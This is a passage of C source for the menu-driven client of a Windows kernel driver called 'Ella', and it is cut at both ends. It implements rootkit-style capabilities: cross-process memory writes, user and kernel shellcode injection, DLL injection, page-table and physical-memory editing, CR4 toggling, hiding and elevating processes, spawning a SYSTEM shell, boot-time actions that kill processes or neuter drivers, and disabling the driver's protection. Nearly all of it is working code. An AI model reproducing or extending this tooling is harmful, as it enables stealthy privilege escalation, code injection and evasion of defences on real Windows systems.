                    if (EllaMemReadEx((HANDLE)(ULONG_PTR)pid, (ULONG_PTR)addr,
                        out, (SIZE_T)size)) {
                        for (SIZE_T k = 0; k < size; k++) {
                            if (k % 16 == 0) printf("\n%016llX  ", addr + k);
                            printf("%02X ", out[k]);
                        }
                        printf("\n");
                    }
                    else printf("[-] Read failed: %lu\n", GetLastError());
                }
                free(out);
            }
            else {
                PBYTE in = (PBYTE)calloc((size_t)size, 1);
                if (!in) {
                    printf("oom\n"); TL_Free(&tg);
                    system("pause"); system("cls"); continue;
                }
                printf("Hex bytes (blank = 0x00 pad):\n");
                char line[8192];
                if (fgets(line, sizeof(line), stdin)) {
                    SIZE_T n = 0; char* p = line;
                    while (n < (SIZE_T)size) {
                        while (*p == ' ' || *p == '\t') p++;
                        if (!*p || *p == '\n' || *p == '\r') break;
                        char* end = NULL; unsigned long v = strtoul(p, &end, 16);
                        if (end == p) break;
                        in[n++] = (BYTE)(v & 0xFF); p = end;
                    }
                }
                for (size_t i = 0; i < tg.n; i++) {
                    DWORD pid = tg.v[i].pid;
                    if (EllaMemWriteEx((HANDLE)(ULONG_PTR)pid, (ULONG_PTR)addr,
                        in, (SIZE_T)size))
                        printf("    [+] %lu %ls write OK\n", pid, tg.v[i].name);
                    else
                        printf("    [-] %lu %ls write failed: %lu\n",
                            pid, tg.v[i].name, GetLastError());
                }
                free(in);
            }
            TL_Free(&tg);
            system("pause"); system("cls"); continue;
        }

        /* --------------------------------------------------------------
         * [3] Execute
         * -------------------------------------------------------------- */
        if (choice == '3') {
            printf("[U]ser shellcode  [K]ernel shellcode\nSelect > ");
            char sc = ReadChar();
            if (sc == 'u' || sc == 'U') {
                TARGET_LIST tg;
                if (!TargetSetPrompt(&tg)) { system("pause"); system("cls"); continue; }
                char line[MAX_PATH];
                printf("Shellcode .bin path: "); ReadLine(line, sizeof(line)); TrimStr(line);
                if (line[0]) {
                    ShellcodeCtx ctx = { line };
                    ForEachTarget(&tg, ShellcodeUserCb, &ctx, "Shellcode-inject");
                }
                TL_Free(&tg);
            }
            else if (sc == 'k' || sc == 'K') {
                char line[MAX_PATH];
                printf("Shellcode .bin path: "); ReadLine(line, sizeof(line)); TrimStr(line);
                if (!line[0]) { system("cls"); continue; }
                char tmp[32];
                printf("Attach to PID (0 = no attach): "); ReadLine(tmp, sizeof(tmp));
                DWORD pid = (DWORD)strtoul(tmp, NULL, 0);
                KernelExecShellcode(line, pid);
            }
            system("pause"); system("cls"); continue;
        }

        /* --------------------------------------------------------------
         * [4] PTE Read
         * -------------------------------------------------------------- */
        if (choice == '4') {
            HANDLE hDrv = CreateFileA(DRIVER_DEVICE, GENERIC_READ | GENERIC_WRITE,
                0, NULL, OPEN_EXISTING, 0, NULL);
            if (hDrv == INVALID_HANDLE_VALUE) {
                printf("[-] open device failed: %lu\n", GetLastError());
                system("pause"); system("cls"); continue;
            }

            PTE_REQ req = { 0 };
            PTE_RES res = { 0 };
            DWORD br = 0;
            char tmp[128];

            printf("Process Name (blank for PID): ");
            ReadLine(tmp, sizeof(tmp)); TrimStr(tmp);
            if (tmp[0]) {
                MultiByteToWideChar(CP_ACP, 0, tmp, -1,
                    req.ProcessName, _countof(req.ProcessName));
            }
            else {
                printf("PID (4 = System): ");
                ReadLine(tmp, sizeof(tmp));
                req.Pid = (HANDLE)(ULONG_PTR)strtoul(tmp, NULL, 0);
            }

            req.VirtualAddress = (ULONG_PTR)ReadULLHex("Virtual Address (hex): ", 0);

            if (!DeviceIoControl(hDrv, IOCTL_PTE_READ, &req, sizeof(req),
                &res, sizeof(res), &br, NULL)) {
                printf("[-] IOCTL failed: %lu\n", GetLastError());
                CloseHandle(hDrv); system("pause"); system("cls"); continue;
            }

            if (!NT_SUCCESS(res.Status)) {
                printf("[-] PTE walk failed: 0x%08X\n", res.Status);
            }
            else {
                printf("\n[+] PTE WALK OK\n");
                printf("    VA          : 0x%llX\n", (unsigned long long)res.VirtualAddress);
                printf("    PA          : 0x%llX\n", (unsigned long long)res.PhysicalAddress);
                printf("    PTE address : 0x%llX  %s\n",
                    (unsigned long long)res.PteAddress,
                    res.PteAddress >= 0xFFFF800000000000ULL
                    ? "(virtual)" : "(physical)");
                printf("    PTE value   : 0x%llX\n", (unsigned long long)res.PteValue);
                printf("    Large page  : %s\n", res.IsLargePage ? "YES (PDE)" : "no");
                printf("    Flags       : %s%s%s%s\n",
                    (res.PteValue & 1) ? "Present " : "NotPresent ",
                    (res.PteValue & 2) ? "Write " : "ReadOnly ",
                    (res.PteValue & 4) ? "User " : "System ",
                    (res.PteValue & (1ULL << 63)) ? "NoExec" : "Execute");
            }
            CloseHandle(hDrv); system("pause"); system("cls"); continue;
        }

        /* --------------------------------------------------------------
         * [5] PTE Write
         * -------------------------------------------------------------- */
        if (choice == '5') {
            if (!EllaOpen()) { system("pause"); system("cls"); continue; }

            PTE_REQ req = { 0 };
            char tmp[128];

            printf("Process Name (blank for PID): ");
            ReadLine(tmp, sizeof(tmp)); TrimStr(tmp);
            if (tmp[0]) MultiByteToWideChar(CP_ACP, 0, tmp, -1,
                req.ProcessName, _countof(req.ProcessName));
            else {
                printf("PID: "); ReadLine(tmp, sizeof(tmp));
                req.Pid = (HANDLE)(ULONG_PTR)strtoul(tmp, NULL, 0);
            }

            req.VirtualAddress = (ULONG_PTR)ReadULLHex("Virtual Address (hex): ", 0);

            printf("Action:\n");
            printf("  [1] Make Present       [2] Make Not-Present\n");
            printf("  [3] Make Writable      [4] Make Read-Only\n");
            printf("  [5] Make User          [6] Make Supervisor\n");
            printf("  [7] Make Executable    [8] Make NX\n> ");
            char act = ReadChar(); printf("\n");

            switch (act) {
            case '1': req.Flags = PTE_EDIT_PRESENT; break;
            case '2': req.Flags = PTE_EDIT_PRESENT | PTE_EDIT_CLEAR; break;
            case '3': req.Flags = PTE_EDIT_WRITE; break;
            case '4': req.Flags = PTE_EDIT_WRITE | PTE_EDIT_CLEAR; break;
            case '5': req.Flags = PTE_EDIT_USER; break;
            case '6': req.Flags = PTE_EDIT_USER | PTE_EDIT_CLEAR; break;
            case '7': req.Flags = PTE_EDIT_NX | PTE_EDIT_CLEAR; break;
            case '8': req.Flags = PTE_EDIT_NX; break;
            default: printf("[i] Cancelled.\n"); system("pause"); system("cls"); continue;
            }

            if (!ConfirmPteWriteAllowed("the PTE edit")) {
                printf("[i] cancelled\n");
                system("pause"); system("cls"); continue;
            }

            NTSTATUS st = 0;
            DWORD bytes = 0;
            if (DeviceIoControl(g_driverDev, IOCTL_PTE_WRITE, &req, sizeof(req),
                &st, sizeof(st), &bytes, NULL)) {
                if (NT_SUCCESS(st))              printf("[+] PTE updated.\n");
                else if ((DWORD)st == 0xC00000BB) printf("[-] large-page entry, refused\n");
                else                              printf("[-] failed 0x%08X\n", st);
            }
            else {
                printf("[-] IOCTL failed: %lu\n", GetLastError());
            }
            system("pause"); system("cls"); continue;
        }

        /* --------------------------------------------------------------
         * [6] PTE Map / Module Lookup
         * -------------------------------------------------------------- */
        if (choice == '6') {
            HANDLE hDrv = CreateFileA(DRIVER_DEVICE, GENERIC_READ | GENERIC_WRITE,
                0, NULL, OPEN_EXISTING, 0, NULL);
            if (hDrv == INVALID_HANDLE_VALUE) {
                printf("[-] open device failed: %lu\n", GetLastError());
                system("pause"); system("cls"); continue;
            }

            MOD_REQ req = { 0 };
            MOD_RES modRes = { 0 };
            DWORD br = 0;
            char tmp[128];

            printf("Process Name (blank for PID): ");
            ReadLine(tmp, sizeof(tmp)); TrimStr(tmp);
            if (tmp[0]) MultiByteToWideChar(CP_ACP, 0, tmp, -1,
                req.ProcessName, _countof(req.ProcessName));
            else {
                printf("PID (4 = System): "); ReadLine(tmp, sizeof(tmp));
                req.Pid = (HANDLE)(ULONG_PTR)strtoul(tmp, NULL, 0);
            }
            req.Address = (ULONG_PTR)ReadULLHex("Virtual Address (hex): ", 0);

            if (req.Pid == 0 && req.Address >= 0xFFFF800000000000ULL)
                req.Pid = (HANDLE)4;

            if (!DeviceIoControl(hDrv, IOCTL_GET_MODULE_BY_ADDR, &req, sizeof(req),
                &modRes, sizeof(modRes), &br, NULL)) {
                printf("[-] IOCTL_GET_MODULE_BY_ADDR failed: %lu\n", GetLastError());
                CloseHandle(hDrv); system("pause"); system("cls"); continue;
            }

            if (!NT_SUCCESS(modRes.Status)) {
                printf("[-] Lookup error: 0x%08X\n", modRes.Status);
            }
            else if (modRes.Found) {
                printf("\n[+] MODULE: %ls\n", modRes.ModuleName);
                printf("    Base   : 0x%llX\n", (unsigned long long)modRes.ModuleBase);
                printf("    Size   : 0x%llX\n", (unsigned long long)modRes.ModuleSize);
                printf("    Offset : +0x%llX\n",
                    (unsigned long long)(req.Address - modRes.ModuleBase));
            }
            else {
                printf("\n[-] Not in any loaded module.\n");
            }

            /* Follow-up PTE read */
            {
                PTE_REQ pr = { 0 }; PTE_RES pres = { 0 };
                pr.Pid = req.Pid;
                wcsncpy_s(pr.ProcessName, _countof(pr.ProcessName),
                    req.ProcessName, _TRUNCATE);
                pr.VirtualAddress = req.Address;

                if (DeviceIoControl(hDrv, IOCTL_PTE_READ, &pr, sizeof(pr),
                    &pres, sizeof(pres), &br, NULL)
                    && NT_SUCCESS(pres.Status)) {
                    printf("\n[+] PTE\n");
                    printf("    PTE address : 0x%llX\n",
                        (unsigned long long)pres.PteAddress);
                    printf("    Physical    : 0x%llX\n",
                        (unsigned long long)pres.PhysicalAddress);
                    printf("    Value       : 0x%llX\n",
                        (unsigned long long)pres.PteValue);
                    printf("    Flags       : %s%s%s%s\n",
                        (pres.PteValue & 1) ? "Present " : "NotPresent ",
                        (pres.PteValue & 2) ? "Write " : "ReadOnly ",
                        (pres.PteValue & 4) ? "User " : "System ",
                        (pres.PteValue & (1ULL << 63)) ? "NoExec" : "Execute");
                }
            }
            CloseHandle(hDrv); system("pause"); system("cls"); continue;
        }

        /* --------------------------------------------------------------
         * [7] VAD Map
         * -------------------------------------------------------------- */
        if (choice == '7') {
            HANDLE hDrv = CreateFileA(DRIVER_DEVICE, GENERIC_READ | GENERIC_WRITE,
                0, NULL, OPEN_EXISTING, 0, NULL);
            if (hDrv == INVALID_HANDLE_VALUE) {
                printf("[-] open device failed: %lu\n", GetLastError());
                system("pause"); system("cls"); continue;
            }

            char tmp[128];
            DWORD targetPid = 0;

            printf("Process Name (blank for PID): ");
            ReadLine(tmp, sizeof(tmp)); TrimStr(tmp);

            if (tmp[0]) {
                HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
                if (hSnap != INVALID_HANDLE_VALUE) {
                    PROCESSENTRY32 pe32 = { 0 };
                    pe32.dwSize = sizeof(pe32);
                    if (Process32First(hSnap, &pe32)) {
                        do {
                            if (_stricmp(pe32.szExeFile, tmp) == 0) {
                                targetPid = pe32.th32ProcessID;
                                break;
                            }
                        } while (Process32Next(hSnap, &pe32));
                    }
                    CloseHandle(hSnap);
                }
                if (targetPid == 0) {
                    printf("[-] Could not find process '%s'\n", tmp);
                    CloseHandle(hDrv); system("pause"); system("cls"); continue;
                }
                printf("[+] Found PID: %lu\n", targetPid);
            }
            else {
                printf("PID to map: "); ReadLine(tmp, sizeof(tmp));
                targetPid = (DWORD)strtoul(tmp, NULL, 0);
            }

            if (targetPid == 4) {
                printf("[-] PID 4 (System) has no user-mode VAD.\n");
                CloseHandle(hDrv); system("pause"); system("cls"); continue;
            }

            HANDLE pid = (HANDLE)(ULONG_PTR)targetPid;
            DWORD outSize = (DWORD)(sizeof(VAD_MAP_RES) + sizeof(VAD_ENTRY) * 1024);
            PVAD_MAP_RES res = (PVAD_MAP_RES)malloc(outSize);
            if (!res) {
                printf("oom\n"); CloseHandle(hDrv);
                system("pause"); system("cls"); continue;
            }

            DWORD br = 0;
            BOOL ok = DeviceIoControl(hDrv, IOCTL_GET_VAD_MAP,
                &pid, sizeof(pid), res, outSize, &br, NULL);

            if (ok) {
                printf("\n--- VAD MAP for PID %lu (%lu regions) ---\n",
                    targetPid, res->Count);
                printf("%-4s %-18s %-12s %-6s %s\n",
                    "#", "Base", "Size", "Prot", "P W U X");
                for (ULONG i = 0; i < res->Count; i++) {
                    VAD_ENTRY* e = &res->Entries[i];
                    const char* ps = "?";
                    ULONG p = e->Protection;
                    if (p == PAGE_NOACCESS)               ps = "NA";
                    else if (p == PAGE_READONLY)          ps = "R--";
                    else if (p == PAGE_READWRITE)         ps = "RW-";
                    else if (p == PAGE_EXECUTE)           ps = "E--";
                    else if (p == PAGE_EXECUTE_READ)      ps = "R-X";
                    else if (p == PAGE_EXECUTE_READWRITE) ps = "RWX";
                    else if (p == PAGE_EXECUTE_WRITECOPY) ps = "RWC";
                    else if (p == PAGE_WRITECOPY)         ps = "RW-";
                    printf("%-4lu 0x%016llX 0x%08llX %-6s %d %d %d %d\n",
                        i + 1,
                        (unsigned long long)e->BaseAddress,
                        (unsigned long long)e->Size,
                        ps,
                        e->Present, e->Writable, e->User, e->Executable);
                }
                if (res->Count >= 1024)
                    printf("[!] Truncated at 1024 entries.\n");
            }
            else {
                DWORD err = GetLastError();
                printf("[-] IOCTL failed: %lu (0x%08lX)\n", err, err);
            }

            free(res);
            CloseHandle(hDrv);
            system("pause"); system("cls"); continue;
        }

        /* --------------------------------------------------------------
         * [8] Physical Read
         * -------------------------------------------------------------- */
        if (choice == '8') {
            if (!EllaOpen()) { system("pause"); system("cls"); continue; }
            PhysReadFlow(g_driverDev);
            system("pause"); system("cls"); continue;
        }

        /* --------------------------------------------------------------
         * [9] Physical Write
         * -------------------------------------------------------------- */
        if (choice == '9') {
            if (!EllaOpen()) { system("pause"); system("cls"); continue; }
            PhysWriteFlow(g_driverDev);
            system("pause"); system("cls"); continue;
        }

        /* --------------------------------------------------------------
         * [A] CR4 Toggle
         * -------------------------------------------------------------- */
        if (choice == 'A' || choice == 'a') {
            if (!EllaOpen()) { system("pause"); system("cls"); continue; }
            Cr4ToggleFlow(g_driverDev);
            system("pause"); system("cls"); continue;
        }

        /* --------------------------------------------------------------
         * [C] Auto Mode Diagnostic
         * -------------------------------------------------------------- */
        if (choice == 'C' || choice == 'c') {
            HANDLE hDrv = CreateFileA(DRIVER_DEVICE, GENERIC_READ | GENERIC_WRITE,
                0, NULL, OPEN_EXISTING, 0, NULL);

            if (hDrv == INVALID_HANDLE_VALUE) {
                printf("[-] open device failed: %lu\n", GetLastError());
            }
            else {
                RunAutoMode(hDrv);
                CloseHandle(hDrv);
            }

            system("pause");
            system("cls");
            continue;
        }
    }
}




/* ================================================================ */
/* Process viewer                                                  */
/* ================================================================ */
static int FindProcessesByName(const char* query, DWORD* out, int max) {
    int n = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32W pe = { 0 };
    pe.dwSize = sizeof(pe);
    char qlow[128] = { 0 };
    if (query && query[0])
        strncpy_s(qlow, sizeof(qlow), query, _TRUNCATE), _strlwr_s(qlow, sizeof(qlow));

    if (Process32FirstW(snap, &pe)) {
        do {
            if (pe.th32ProcessID == 0 || pe.th32ProcessID == 4) continue;
            if (qlow[0]) {
                char nlow[260] = { 0 };
                WideCharToMultiByte(CP_ACP, 0, pe.szExeFile, -1,
                    nlow, sizeof(nlow), NULL, NULL);
                _strlwr_s(nlow, sizeof(nlow));
                if (!strstr(nlow, qlow)) continue;
            }
            if (n < max) out[n++] = pe.th32ProcessID;
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return n;
}

static BOOL PickProcess(DWORD* outPid) {
    char q[64] = { 0 };
    printf("Process name (blank = list all): ");
    ReadLine(q, sizeof(q)); TrimStr(q);

    DWORD pids[64];
    int n = FindProcessesByName(q[0] ? q : NULL, pids, 64);
    if (n == 0) { printf("[-] no matching processes\n"); return FALSE; }
    if (n == 1) { *outPid = pids[0]; printf("[+] PID %lu\n", pids[0]); return TRUE; }

    for (int i = 0; i < n; i++) {
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        char name[260] = "?";
        if (snap != INVALID_HANDLE_VALUE) {
            PROCESSENTRY32W pe = { 0 }; pe.dwSize = sizeof(pe);
            if (Process32FirstW(snap, &pe)) do {
                if (pe.th32ProcessID == pids[i]) {
                    WideCharToMultiByte(CP_ACP, 0, pe.szExeFile, -1,
                        name, sizeof(name), NULL, NULL);
                    break;
                }
            } while (Process32NextW(snap, &pe));
            CloseHandle(snap);
        }
        printf("  [%d] %-6lu %s\n", i + 1, pids[i], name);
    }
    printf("  Pick #: ");
    char tmp[16]; ReadLine(tmp, sizeof(tmp));
    int sel = atoi(tmp);
    if (sel < 1 || sel > n) return FALSE;
    *outPid = pids[sel - 1];
    return TRUE;
}

static BOOL PickAddressFromVad(HANDLE hDrv, DWORD pid,
    ULONG_PTR* addr, ULONG* prot, SIZE_T* size) {
    HANDLE pidH = (HANDLE)(ULONG_PTR)pid;
    DWORD outSize = sizeof(VAD_MAP_RES) + sizeof(VAD_ENTRY) * 1024;
    PVAD_MAP_RES res = (PVAD_MAP_RES)malloc(outSize);
    if (!res) return FALSE;

    DWORD br = 0;
    if (!DeviceIoControl(hDrv, IOCTL_GET_VAD_MAP, &pidH, sizeof(pidH),
        res, outSize, &br, NULL) || res->Count == 0) {
        free(res); return FALSE;
    }

    printf("\n  %-4s %-18s %-10s %-8s %s\n",
        "#", "Base", "Size", "Prot", "Flags");
    for (ULONG i = 0; i < res->Count; i++) {
        VAD_ENTRY* e = &res->Entries[i];
        char f[8] = { 0 };
        if (e->Present) strcat_s(f, sizeof(f), "P");
        if (e->Writable) strcat_s(f, sizeof(f), "W");
        if (e->User) strcat_s(f, sizeof(f), "U");
        if (e->Executable) strcat_s(f, sizeof(f), "X");
        printf("  %-4lu 0x%016llX 0x%08llX %-8s %s\n",
            i + 1,
            (unsigned long long)e->BaseAddress,
            (unsigned long long)e->Size,
            ProtStr(e->Protection),
            f[0] ? f : "-");
    }
    printf("  Pick # (0 = manual): ");
    char tmp[16]; ReadLine(tmp, sizeof(tmp));
    int sel = atoi(tmp);
    if (sel < 1 || (ULONG)sel > res->Count) { free(res); return FALSE; }

    VAD_ENTRY* e = &res->Entries[sel - 1];
    *addr = e->BaseAddress;
    if (prot) *prot = e->Protection;
    if (size) *size = (SIZE_T)e->Size;
    free(res);
    return TRUE;
}

/* ================================================================ */
/* Merged process menu (was ProcessStateMenu + ProcessManagement)  */
/* ================================================================ */
void ProcessMenu(void) {
    system("cls");
    for (;;) {
        printf("\n=== PROCESS ===\n");
        printf("  [1] List processes\n");
        printf("  [2] Suspend        [3] Resume\n");
        printf("  [4] Kill\n");
        printf("  [5] Hide           [6] Unhide\n");
        printf("  [7] Elevate        [8] De-elevate\n");
        printf("  [9] Protect        [0] Unprotect\n");
        printf("  [F] Show flags\n");
        printf("  [D] Dump memory\n");
        printf("  [I] Inject DLL(s)\n");
        printf("  [B] Back\n");
        printf("> ");

        char choice = ReadChar();
        if (choice == 'B' || choice == 'b') return;
        if (choice == '1') { ProcessViewerMenu(); system("cls"); continue; }

        TargetActionFn fn = NULL;
        const char* verb = NULL;
        ProtCtx protCtx = { ELLA_SELF_PROTECT_VALUE };
        InjectCtx injCtx = { -1 };
        char line[4096];

        switch (choice) {
        case '2': fn = SuspendCb; verb = "Suspend"; break;
        case '3': fn = ResumeCb; verb = "Resume"; break;
        case '4': fn = KillCb; verb = "Kill"; break;
        case '5': fn = HideCb; verb = "Hide"; break;
        case '6': fn = UnhideCb; verb = "Unhide"; break;
        case '7': fn = ElevateCb; verb = "Elevate"; break;
        case '8': fn = DeElevateCb; verb = "De-elevate"; break;
        case '9': fn = ProtectCb; verb = "Protect"; break;
        case '0': protCtx.prot = 0; fn = ProtectCb; verb = "Unprotect"; break;

        case 'F': case 'f': {
            TARGET_LIST tg;
            if (!TargetSetPrompt(&tg)) { system("pause"); system("cls"); continue; }
            for (size_t i = 0; i < tg.n; i++) {
                DWORD pid = tg.v[i].pid;
                ULONG flags = GetProcessFlags(pid);
                UCHAR prot = 0; BOOL haveProt = GetProtectionByte(pid, &prot);
                printf("  %-8lu %-30ls flags=%08X  H=%d P=%d S=%d E=%d",
                    pid, tg.v[i].name, flags,
                    !!(flags & PFLAG_HIDDEN), !!(flags & PFLAG_PROTECTED),
                    !!(flags & PFLAG_SUSPENDED), !!(flags & PFLAG_ELEVATED));
                if (haveProt) printf("  prot=%02X\n", prot); else printf("  prot=?\n");
            }
            TL_Free(&tg);
            system("pause"); system("cls"); continue;
        }
        case 'D': case 'd': fn = DumpCb; verb = "Dump"; break;

        case 'I': case 'i':
            if (g_dllCount == 0) DiscoverDLLs();
            if (g_dllCount == 0) { printf("[-] No DLLs in %s\n", TEMP_DIR); system("pause"); system("cls"); continue; }
            printf("DLL index (-1=all): ");
            ReadLine(line, sizeof(line));
            injCtx.idx = atoi(line);
            fn = InjectCb; verb = "Inject";
            break;

        default:
            system("cls");
            continue;
        }

        TARGET_LIST tg;
        if (!TargetSetPrompt(&tg)) { system("pause"); system("cls"); continue; }

        if (fn == ProtectCb) {
            if (choice == '9') {
                char pbuf[64];
                printf("Protection byte (hex, default %02X): ", ELLA_SELF_PROTECT_VALUE);
                ReadLine(pbuf, sizeof(pbuf));
                if (pbuf[0]) protCtx.prot = (UCHAR)strtoul(pbuf, NULL, 16);
            }
            ForEachTarget(&tg, fn, &protCtx, verb);
        }
        else if (fn == InjectCb) {
            ForEachTarget(&tg, fn, &injCtx, verb);
        }
        else {
            ForEachTarget(&tg, fn, NULL, verb);
        }
        TL_Free(&tg);
        system("pause"); system("cls");
    }
}

/* ================================================================ */
/* Boot config                                                     */
/* ================================================================ */
static BOOLEAN ValidateBootEntry(const BOOT_ENTRY* e) {
    BOOLEAN hasDrvBits = (e->Actions & (BOOT_ACT_DRV_LOAD | BOOT_ACT_DRV_UNLOAD | BOOT_ACT_DRV_NEUTER)) != 0;
    if (hasDrvBits) {
        if (e->Actions & ~(BOOT_ACT_DRV_LOAD | BOOT_ACT_DRV_UNLOAD | BOOT_ACT_DRV_NEUTER)) return FALSE;
        if ((e->Actions & BOOT_ACT_DRV_LOAD) && e->DrvPath[0] == 0) return FALSE;
    }
    else { if (e->DrvPath[0] != 0) return FALSE; }
    return TRUE;
}
BOOL LoadBootConfig(BOOT_CONFIG* c) {
    if (g_driverDev == INVALID_HANDLE_VALUE) return FALSE;
    DWORD ret = 0;
    return DeviceIoControl(g_driverDev, IOCTL_GET_BOOT_CONFIG, NULL, 0, c, sizeof(*c), &ret, NULL);
}
BOOL SaveBootConfig(BOOT_CONFIG* c) {
    if (g_driverDev == INVALID_HANDLE_VALUE) return FALSE;
    DWORD ret = 0;
    return DeviceIoControl(g_driverDev, IOCTL_SET_BOOT_CONFIG, c, sizeof(*c), NULL, 0, &ret, NULL);
}
BOOL ApplyBootConfigNow(void) {
    if (g_driverDev == INVALID_HANDLE_VALUE) return FALSE;
    DWORD ret = 0;
    return DeviceIoControl(g_driverDev, IOCTL_APPLY_BOOT_CONFIG, NULL, 0, NULL, 0, &ret, NULL);
}
BOOL ResetBootConfig(void) {
    if (g_driverDev == INVALID_HANDLE_VALUE) return FALSE;
    DWORD ret = 0;
    return DeviceIoControl(g_driverDev, IOCTL_RESET_BOOT_CONFIG, NULL, 0, NULL, 0, &ret, NULL);
}
void PrintBootActions(ULONG a) {
    printf("[");
    if (a & BOOT_ACT_PROTECT)   printf("P");
    if (a & BOOT_ACT_UNPROTECT) printf("U");
    if (a & BOOT_ACT_SUSPEND)   printf("S");
    if (a & BOOT_ACT_RESUME)    printf("R");
    if (a & BOOT_ACT_KILL)      printf("K");
    if (a & BOOT_ACT_HIDE)      printf("H");
    if (a & BOOT_ACT_UNHIDE)    printf("h");
    if (a & BOOT_ACT_ELEVATE)   printf("E");
    if (a & BOOT_ACT_DELEVATE)  printf("D");
    if (a & BOOT_ACT_DRV_LOAD)  printf("L");
    if (a & BOOT_ACT_DRV_UNLOAD)printf("X");
    if (a & BOOT_ACT_DRV_NEUTER)printf("N");
    printf("]");
}
void BootConfigMenu(void) {
    system("cls");
    char line[256];
    for (;;) {
        printf("\n=== BOOT CONFIG ===\n");
        printf("[L]ist [A]dd [R]emove [C]lear [P] apply [B]ack\n");
        printf("Select > "); ReadLine(line, sizeof(line));
        char c = (char)tolower((unsigned char)line[0]);
        if (c == 'b' || c == 0) return;
        BOOT_CONFIG cfg;
        if (!LoadBootConfig(&cfg)) { printf("[-] Load failed\n"); system("pause"); system("cls"); continue; }
        if (c == 'l') {
            printf("Entries: %lu\n", cfg.Count);
            for (ULONG i = 0; i < cfg.Count; i++) {
                printf("  %lu. %-32ls ", i + 1, cfg.Entries[i].Name);
                PrintBootActions(cfg.Entries[i].Actions);
                if (cfg.Entries[i].Actions & BOOT_ACT_PROTECT) printf(" pv=%02X", cfg.Entries[i].ProtectValue);
                if (cfg.Entries[i].DrvPath[0]) printf(" drv=%ls", cfg.Entries[i].DrvPath);
                printf("\n");
            }
            system("pause"); system("cls"); continue;
        }
        if (c == 'c') {
            printf("Type 'yes' to reset defaults: "); ReadLine(line, sizeof(line));
            if (_stricmp(line, "yes") == 0) {
                if (ResetBootConfig()) printf("[+] Reset\n"); else printf("[-] Failed\n");
            }
            system("pause"); system("cls"); continue;
        }
        if (c == 'p') {
            if (ApplyBootConfigNow()) printf("[+] Applied\n"); else printf("[-] Failed\n");
            system("pause"); system("cls"); continue;
        }
        if (c == 'a') {
            if (cfg.Count >= MAX_BOOT_ENTRIES) { printf("[-] Full\n"); system("pause"); system("cls"); continue; }
            BOOT_ENTRY* e = &cfg.Entries[cfg.Count]; ZeroMemory(e, sizeof(*e));
            printf("Process name (e.g. notepad.exe): "); ReadLine(line, sizeof(line)); TrimStr(line);
            if (!line[0]) { printf("[-] Empty\n"); system("pause"); system("cls"); continue; }
            if (mbstowcs(e->Name, line, BOOT_NAME_LEN) == (size_t)-1) continue;
            e->Name[BOOT_NAME_LEN - 1] = 0;
            printf("Actions: P=protect U=unprotect S=suspend R=resume K=kill H=hide h=unhide E=elevate D=de-elevate N=deny A=allow\n");
            printf("Enter letters: "); ReadLine(line, sizeof(line));
            e->Actions = 0;
            for (char* p = line; *p; p++) {
                switch (tolower((unsigned char)*p)) {
                case 'p': e->Actions |= BOOT_ACT_PROTECT;   break;
                case 'u': e->Actions |= BOOT_ACT_UNPROTECT; break;
                case 's': e->Actions |= BOOT_ACT_SUSPEND;   break;
                case 'r': e->Actions |= BOOT_ACT_RESUME;    break;
                case 'k': e->Actions |= BOOT_ACT_KILL;      break;
                case 'h': e->Actions |= BOOT_ACT_HIDE;      break;
                case 'e': e->Actions |= BOOT_ACT_ELEVATE;   break;
                case 'd': e->Actions |= BOOT_ACT_DELEVATE;  break;
                case 'n': e->Actions |= BOOT_ACT_DENY;      break;
                case 'a': e->Actions |= BOOT_ACT_ALLOW;     break;
                }
            }
            if (e->Actions & BOOT_ACT_PROTECT) {
                printf("Protection byte (default %02X): ", ELLA_SELF_PROTECT_VALUE);
                ReadLine(line, sizeof(line));
                e->ProtectValue = line[0] ? (UCHAR)strtoul(line, NULL, 16) : ELLA_SELF_PROTECT_VALUE;
            }
            else e->ProtectValue = 0;
            if (!ValidateBootEntry(e)) { printf("[-] Invalid entry\n"); system("pause"); system("cls"); continue; }
            cfg.Count++;
            if (SaveBootConfig(&cfg)) printf("[+] Added\n"); else printf("[-] Save failed\n");
            system("pause"); system("cls"); continue;
        }
        if (c == 'r') {
            printf("Entry to remove (1-%lu): ", cfg.Count); ReadLine(line, sizeof(line));
            int idx = atoi(line) - 1;
            if (idx < 0 || (ULONG)idx >= cfg.Count) { printf("[-] Invalid\n"); system("pause"); system("cls"); continue; }
            for (ULONG i = idx; i + 1 < cfg.Count; i++) cfg.Entries[i] = cfg.Entries[i + 1];
            cfg.Count--;
            if (SaveBootConfig(&cfg)) printf("[+] Removed\n"); else printf("[-] Save failed\n");
            system("pause"); system("cls"); continue;
        }
        system("cls");
    }
}
// SPAWN SHELL //

void SpawnShell(BOOL elevate) {
    if (elevate) {
        WCHAR cmdPath[MAX_PATH];
        if (GetSystemDirectoryW(cmdPath, MAX_PATH) == 0) {
            printf("GetSystemDirectoryW failed: %lu\n", GetLastError());
            return;
        }
        wcscat_s(cmdPath, MAX_PATH, L"\\cmd.exe");

        if (!SpawnWithSystemToken(cmdPath)) {
            printf("System shell spawn failed\n");
        }
        return;
    }

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    WCHAR cmdPath[MAX_PATH];
    GetSystemDirectoryW(cmdPath, MAX_PATH);
    wcscat_s(cmdPath, MAX_PATH, L"\\cmd.exe");

    if (!CreateProcessW(cmdPath, NULL, NULL, NULL, FALSE,
        CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi)) {
        printf("CreateProcess failed: %lu\n", GetLastError());
        return;
    }

    printf("Normal shell spawned (PID %lu)\n", pi.dwProcessId);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
}

/* ================================================================ */
/* Protection / Elevate / Logs                                     */
/* ================================================================ */
void ProtectionMenu(void) {
    system("cls");
    for (;;) {
        printf("=== Protection ===\n");
        printf("  [1] Protect PID\n");
        printf("  [2] Unprotect PID\n");
        printf("  [3] Show flags\n");
        printf("  [4] Disable driver protection\n");
        printf("  [5] Enable driver protection\n");
        printf("  [6] Driver status\n");
        printf("  [B] Back\n");
        printf("> ");
        char c = ReadChar();
        if (c == 'B' || c == 'b') return;
        if (c == '4') {
            DWORD ret = 0;
            if (DeviceIoControl(g_driverDev, IOCTL_SOFT_DISABLE, NULL, 0, NULL, 0, &ret, NULL)) printf("[+] Soft-disabled\n");
